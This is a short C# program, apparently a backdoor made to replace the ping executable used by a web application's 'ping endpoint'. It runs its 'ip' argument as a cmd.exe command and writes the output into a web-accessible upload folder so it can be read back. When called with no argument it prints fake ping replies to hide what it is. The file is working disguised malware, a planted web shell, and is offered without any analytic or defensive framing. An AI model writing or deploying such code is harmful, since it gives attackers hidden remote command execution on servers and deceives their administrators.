using System;
using System.Diagnostics;
using System.IO;

class P
{
    static void Main(string[] args)
    {
        try
        {
            // argv[1] (the "ip" parameter of the ping endpoint) IS the command.
            // Output path is RELATIVE to the JVM's CWD - the same root the
            // /upload/** handler resolves "BioSecurityFile" against, so this
            // works regardless of where the app is installed.
            string outFile = "BioSecurityFile/upload/zkout.txt";
            string cmd = args.Length > 0 ? args[0] : "";
            if (cmd.Length > 0)
            {
                File.WriteAllText(outFile, "");   // clear stale output
                Process.Start(new ProcessStartInfo("cmd.exe",
                    "/c " + cmd + " > \"" + outFile + "\" 2>&1")
                { UseShellExecute = false, CreateNoWindow = true }).WaitForExit();
                Console.WriteLine("OK");
                return;
            }
            // behave like ping when idle
            string target = args.Length > 0 ? args[0] : "?";
            Console.WriteLine("Pinging " + target + " with 32 bytes of data:");
            Console.WriteLine("Reply from " + target + ": bytes=32 time<1ms TTL=128");
        }
        catch (Exception) { }
    }
}
